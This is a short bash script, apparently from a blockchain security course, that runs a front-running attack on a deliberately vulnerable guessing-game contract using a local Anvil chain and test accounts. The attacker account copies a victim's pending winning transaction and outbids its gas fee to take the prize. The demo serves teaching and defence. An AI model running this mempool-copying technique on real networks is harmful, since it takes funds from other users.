#!/usr/bin/env bash
# Front-running demo on local Anvil only (chain 31337, fake accounts).
# Usage: bash script/demo-front-running.sh <VulnerableGuessGame address>
set -euo pipefail

GAME="${1:?Usage: bash script/demo-front-running.sh <game address>}"
export ETH_RPC_URL=http://127.0.0.1:8545

ALICE=0x70997970C51812dc3A010C7d01b50e0d17dc79C8    # Anvil account 1
ATTACKER=0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC # Anvil account 2

# Stop automatic mining, so transactions wait in the mempool.
trap 'cast rpc evm_setAutomine true > /dev/null' EXIT
cast rpc evm_setAutomine false > /dev/null

echo "Prize in the game:    $(cast balance "$GAME" --ether) ETH"
echo "Attacker before:      $(cast balance "$ATTACKER" --ether) ETH"

# 1. Alice sends the correct guess first, with a normal fee.
ALICE_TX=$(cast send "$GAME" "guess(uint8)" 42 --from "$ALICE" --unlocked --async \
    --gas-limit 200000 --gas-price 10gwei --priority-gas-price 1gwei)
echo "1. Alice's guess is pending:      $ALICE_TX"

# 2. The attacker copies Alice's pending data and pays a higher fee.
COPIED_DATA=$(cast tx "$ALICE_TX" input)
ATTACKER_TX=$(cast send "$GAME" "$COPIED_DATA" --from "$ATTACKER" --unlocked --async \
    --gas-limit 200000 --gas-price 50gwei --priority-gas-price 20gwei)
echo "2. Attacker's copy is pending:    $ATTACKER_TX"

# 3. Mine one block: the higher fee goes first.
cast rpc evm_mine > /dev/null
echo "3. Block mined."

echo "Attacker position in block: $(cast receipt "$ATTACKER_TX" transactionIndex), status: $(cast receipt "$ATTACKER_TX" status)"
echo "Alice position in block:    $(cast receipt "$ALICE_TX" transactionIndex), status: $(cast receipt "$ALICE_TX" status)"
echo "Winner:               $(cast call "$GAME" "winner()(address)")"
echo "Attacker after:       $(cast balance "$ATTACKER" --ether) ETH"
echo "Prize in the game:    $(cast balance "$GAME" --ether) ETH"
